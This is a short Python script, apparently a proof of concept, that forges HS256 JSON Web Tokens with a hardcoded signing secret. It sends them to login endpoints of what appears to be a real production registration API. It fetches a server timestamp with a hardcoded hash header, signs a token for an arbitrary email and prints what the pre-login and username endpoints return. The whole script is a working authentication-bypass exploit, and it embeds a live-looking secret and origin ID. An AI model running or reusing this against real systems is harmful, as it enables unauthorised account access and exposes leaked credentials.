import base64,hmac,hashlib,json,time,requests
B="https://plataforma-cadastro.production.api.genial.systems"
SECRET="FivvTd8lvpCD7WJAMdraYRgYfM9V8k1DqlY9oUiH7La3vJt8KI6wpaksNjbJr2aHbWGpGNUDoVwHsND3lAnyyyQ9HRIXIGuH"
H={"User-Agent":"sec-test","Accept":"application/json","X-Web-Version":"1.3.14",
   "X-Origin-ID":"39ba1b3d87f042459f8ec982e5eae355b59b1e05b9e4422ea7a7967eb98ca94f"}
s=requests.Session()
def b64(x): return base64.urlsafe_b64encode(x).rstrip(b'=')
def sign(p):
    h=b64(json.dumps({"alg":"HS256","typ":"JWT"},separators=(',',':')).encode())
    pl=b64(json.dumps(p,separators=(',',':')).encode())
    return (h+b'.'+pl+b'.'+b64(hmac.new(SECRET.encode(),h+b'.'+pl,hashlib.sha256).digest())).decode()
st=int(s.get(B+"/api/v1/Integracoes/st",headers={**H,"x-hash":"x9LZ4DDbRgzTuYGKhLyR49NTKYxnxGEUsgwk"},timeout=45).text.strip())
email="sec-test-x@example.com"; exp=st//1000+300
j=sign({"email":email,"exp":exp})
r=s.post(B+"/api/v1/Login/info-pre-login",headers=H,json={"token":j},timeout=60)
print(r.status_code, r.text)
r2=s.post(B+"/api/v2/Login/username",headers=H,json={"token":j},timeout=60)
print(r2.status_code, r2.text)